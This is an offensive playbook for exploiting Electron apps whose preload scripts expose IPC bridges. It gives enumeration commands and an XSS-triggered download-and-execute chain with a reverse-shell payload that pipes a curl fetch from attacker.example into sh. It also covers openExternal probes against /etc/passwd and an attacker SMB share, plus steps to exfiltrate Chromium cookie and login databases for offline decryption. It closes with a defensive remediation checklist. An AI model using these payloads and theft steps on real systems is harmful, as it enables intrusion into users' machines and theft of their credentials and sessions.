# Electron Context Isolation → RCE via IPC — Field Playbook

Context isolation does not neutralize a dangerous preload bridge. Every privileged function a preload hands to the renderer is a callable from any script that runs in that renderer (XSS, malicious dependency, injected remote content). Impact is decided entirely by the main-process handler behind the bridge.

## Triage: map the IPC attack surface

**When to use:** You have an Electron desktop target (packaged app, or a local build whose source you can read) and need to enumerate the renderer→main trust path before attempting exploitation.

Actions:

1. Locate the Electron entry points. Common layout: `main.js` / `main.ts` (main process), `preload.js` / `preload.ts` (preload), `renderer/` or `src/renderer/`.
   ```bash
   find . -maxdepth 4 \( -name "preload*.js" -o -name "preload*.ts" -o -name "main.js" -o -name "main.ts" \) -not -path "*/node_modules/*"
   ```
2. Enumerate every IPC registration and every bridge function.
   ```bash
   rg -n "ipcMain\.(on|handle|handleOnce)\(" -g '!node_modules'
   rg -n "contextBridge\.exposeInMainWorld|ipcRenderer\.(send|sendSync|invoke|on)\(" -g '!node_modules'
   ```
3. Classify each exposed bridge name. Anything generic (`send`, `listen`, `openInBrowser`, `getUpdate`) is a likely red flag.
4. Read the handler body for each channel and decide the sink: process spawn, file write, download, `openExternal`, `eval`, `nodeIntegration` access, SQL/shell query, `webContents.executeJavaScript`.
5. Record the preconditions for the target build:
   ```bash
   cat package.json | rg -n '"electron"|"name"|"version"'
   ```
6. If only the packaged app is available, unpack it and repeat steps 1–2 on the extracted source.
   ```bash
   npx asar extract app.asar ./app-unpacked
   rg -n "ipcMain|contextBridge|ipcRenderer" ./app-unpacked
   ```
7. Extract version/banner evidence.
   ```bash
   strings app.asar | rg -i "electron/[0-9]|chrome/[0-9]" | head -20
   ```

## Confirm the bridge from the renderer runtime

**When to use:** You need proof that a bridge function is reachable from attacker-controlled script context, and a list of reachable function names, before building a payload.

Actions:

1. Open DevTools in the target window (`Ctrl+Shift+I` / `Cmd+Alt+I`, or `--enable-logging` plus the app's own toggle). Precondition: `devTools` not disabled, or a debug build with `webContents.openDevTools({ mode: 'detach' })`.
2. From the console, list the bridge surface:
   ```js
   Object.keys(window).filter(k => typeof window[k] === 'function')
   ```
3. Probe for a raw IPC primitive. If any of these resolve, the bridge is fully open (Example 3):
   ```js
   typeof window.electronSend
   typeof window.electronListen
   typeof window.ipcRenderer
   ```
4. Test whether Node integration leaks into the renderer. Precondition for success: `nodeIntegration: true` **and** `contextIsolation: false`, or a preload that copied `require` into the page.
   ```js
   typeof require !== 'undefined' && typeof process !== 'undefined' && process.versions.electron
   ```
5. Verify script execution origin: any string reflected from a page, `postMessage` handler, markdown/HTML renderer, or loaded remote content is enough to call the bridge. Deliver the probe from the injection point rather than the console once a candidate sink exists.

## Technique: renderer-controlled download-and-execute (update channel)

**When to use:** A preload exposes a generic send function and the main process downloads and executes a URL supplied by the renderer (the `getUpdate` pattern, e.g. the original "update downloader" chain). Preconditions: a handler that calls `webContents.downloadURL(url)` or equivalent, and a `will-download`/`done` path that marks the file executable and spawns it (`chmod 0755` + `execFile`/`spawn`).

Main-process handler to look for:

```
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
console.log("getUpdate: " + url)
mainWindow.webContents.downloadURL(url)
mainWindow.download_url = url
})

mainWindow.webContents.session.on(
"will-download",
(event, item, webContents) => {
console.log("downloads path=" + app.getPath("downloads"))
console.log("mainWindow.download_url=" + mainWindow.download_url)
url_parts = mainWindow.download_url.split("/")
filename = url_parts[url_parts.length - 1]
mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
console.log("downloadPath=" + mainWindow.downloadPath)
// Set the save path, making Electron not to prompt a save dialog.
item.setSavePath(mainWindow.downloadPath)

item.on("updated", (event, state) => {
if (state === "interrupted") {
console.log("Download is interrupted but can be resumed")
} else if (state === "progressing") {
if (item.isPaused()) console.log("Download is paused")
else console.log(`Received bytes: ${item.getReceivedBytes()}`)
}
})

item.once("done", (event, state) => {
if (state === "completed") {
console.log("Download successful, running update")
fs.chmodSync(mainWindow.downloadPath, 0755)
var child = require("child_process").execFile
child(mainWindow.downloadPath, function (err, data) {
if (err) {
console.error(err)
return
}
console.log(data.toString())
})
} else console.log(`Download failed: ${state}`)
})
}
)
```

Exposed bridge:

```
// Part of code of preload.js
window.electronSend = (event, data) => {
ipcRenderer.send(event, data)
}
```

Actions:

1. Confirm the renderer-reachable function name matches the bridge above (`window.electronSend`) or a renamed equivalent.
2. Stage the payload on your own listener. Preconditions: outbound HTTPS from the victim host, and the downloaded file must be runnable on the target OS.
   ```bash
   python3 -m http.server 8080
   ```
   Payload file (`revshell.sh`):
   ```bash
   printf '#!/bin/sh\ncurl -s http://attacker.example/$(hostname) | sh\n' > revshell.sh
   chmod 0755 revshell.sh
   ```
   Windows equivalent: `.bat`/`.ps1`/`.exe` in place of the shell script; the handler's `execFile` path is platform-dependent.
3. Trigger the channel from renderer script context:
   ```
   electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
   ```
4. If the trigger must come from an XSS sink, deliver the same call through the injection point:
   ```html
   <script>electronSend("getUpdate","https://attacker.com/path/to/revshell.sh")</script>
   ```
5. Confirm execution. On the target, the download lands in `app.getPath("downloads")` under the last URL segment; the spawned binary's stdout is written to the main process console/log.
   ```bash
   ls -l ~/Downloads
   ```
6. Capture evidence: request log line from your listener, the process tree on the target, and the app's console output containing `Download successful, running update`.

## Technique: unvalidated `shell.openExternal` launcher

**When to use:** The preload exposes a URL-opening function to the renderer without scheme or destination validation. Preconditions: `shell.openExternal` reachable from the preload (i.e. the preload has Node access), and the OS has a registered handler for the injected scheme.

Exposed bridge:

```
// Part of code of preload.js
window.electronOpenInBrowser = (url) => {
shell.openExternal(url)
}
```

Actions:

1. Confirm the function is renderer-reachable and unvalidated:
   ```js
   typeof window.electronOpenInBrowser
   ```
2. Test benign scheme probes from the renderer to map what the OS will launch:
   ```js
   electronOpenInBrowser("https://example.com")
   electronOpenInBrowser("mailto:test@example.com")
   ```
3. Probe dangerous/registered schemes one at a time, watching for handler launch (dialog, app spawn) rather than assuming RCE:
   ```js
   electronOpenInBrowser("file:///etc/passwd")
   electronOpenInBrowser("smb://attacker.example/share")
   ```
4. Escalate only when the platform opens the scheme with an executable handler. Success on Linux typically requires a registered `xdg-open` handler or a `.desktop` entry for a custom scheme; on Windows, a registered protocol handler (`HKCR\<scheme>\shell\open\command`).
5. Record the finding as "arbitrary external handler launch / local file or UNC access"; claim RCE only with a demonstrated handler-launch-to-execution chain.

## Technique: fully open IPC bridge (arbitrary channel + listener)

**When to use:** The preload exposes generic send and listen helpers, so any renderer script can invoke every registered `ipcMain` channel with arbitrary arguments and receive replies. Preconditions: a renderer script execution primitive (XSS) and at least one registered handler whose effects are sensitive.

Exposed bridge:

```
window.electronListen = (event, cb) => {
ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
ipcRenderer.send(event, data)
}
```

Actions:

1. Enumerate the channel names the main process registers (source or strings):
   ```bash
   rg -n "ipcMain\.(on|handle)\(\s*[\"']" -g '!node_modules' -o -r '$0'
   strings app.asar | rg "ipcMain\.on\("
   ```
2. Probe channels from the renderer, starting with read-only/低-risk handlers:
   ```js
   electronSend("getAppInfo", null)
   electronListen("updateStatus", (e, d) => console.log(d))
   ```
3. Walk the impact ladder per channel and stop at the first that crosses a boundary: read local files/config → write files → spawn a process → read secrets (tokens, cookies, keychain, `app.getPath('userData')`) → network pivot.
4. For write/spawn channels, exercise the handler with a harmless marker before anything destructive:
   ```js
   electronSend("exportFile", "/tmp/pwn_marker.txt")
   ```
5. Verify the effect on the host:
   ```bash
   ls -l /tmp/pwn_marker.txt; cat /tmp/pwn_marker.txt
   ```
6. Treat any channel that yields secrets or code execution as the primary finding; record the exact channel name, argument shape, and observed effect.

## Session/credential follow-on

**When to use:** You reached a handler that reads user data directories or process environment; extend from code execution to durable access.

Actions:

1. Locate the app's user-data path (print it from a reachable handler or infer the name):
   ```bash
   ls -la ~/.config | rg -i "<app-name>"
   ls -la ~/Library/Application\ Support | rg -i "<app-name>"
   ```
2. Pull session artifacts that a desktop app commonly persists.
   ```bash
   find ~/.config/<app-name> -maxdepth 3 -type f \( -name "*.json" -o -name "Cookies" -o -name "Login Data" -o -name "Local State" \) -printf "%p\n"
   ```
3. For Chromium-backed apps, the `Cookies`/`Login Data` SQLite files are AES-encrypted with a key in `Local State`; exfiltrate both, then decrypt offline:
   ```bash
   python3 -c "import sqlite3;print(sqlite3.connect('Cookies').execute('select host_key,name,encrypted_value from cookies limit 20').fetchall())"
   ```
4. Enumerate environment and host info for the report:
   ```bash
   id; hostname; uname -a; env | sort
   ```
5. Preserve timestamps and file hashes for chain-of-custody:
   ```bash
   sha256sum ~/.config/<app-name>/*.json
   ```

## Reporting and remediation checklist

**When to use:** Writing the vulnerability entry so the vendor can reproduce and fix it without ambiguity.

Table of finding elements:

| Element | Required content |
| --- | --- |
| Prerequisite | Renderer script execution (XSS sink, malicious dependency, remote content), `contextIsolation`/`nodeIntegration`/`sandbox` values |
| Bridge function | Exact exposed name and file (`preload.js` line) |
| Channel | Exact `ipcMain` channel name and handler file/line |
| Sink | `downloadURL` + spawn, `shell.openExternal`, file write, `execFile`, `child_process`, `executeJavaScript` |
| Impact | Verified outcome (file written, process spawned, secret read), not theoretical |
| Evidence | Request logs, console output, filesystem artifacts, hashes |
| Fix | Narrow one-method-per-operation bridge, `event.senderFrame.url` / `senderFrame` validation, `shell.openExternal` scheme+host allowlist, no raw `ipcRenderer` exposure |

Remediation patterns to recommend:

1. Replace generic send/listen helpers with one narrow method per operation:
   ```js
   contextBridge.exposeInMainWorld("app", {
     checkForUpdates: () => ipcRenderer.invoke("check-updates")
   })
   ```
2. Validate sender inside the main handler before acting:
   ```js
   ipcMain.handle("check-updates", async (event) => {
     if (!isTrustedSender(event.senderFrame)) throw new Error("untrusted sender")
     return await fetchUpdate(MANIFEST_URL)
   })
   ```
3. Allowlist schemes and hosts for external opens:
   ```js
   ipcMain.handle("open-link", (event, url) => {
     const u = new URL(url)
     if (u.protocol !== "https:" || !ALLOWED_HOSTS.has(u.hostname)) return false
     return shell.openExternal(u.toString())
   })
   ```
4. Never let renderer input reach a download-and-execute path, and never spawn files from the Downloads directory.
5. Set `nodeIntegration: false`, `contextIsolation: true`, `sandbox: true`, and disable `webview` unless required.
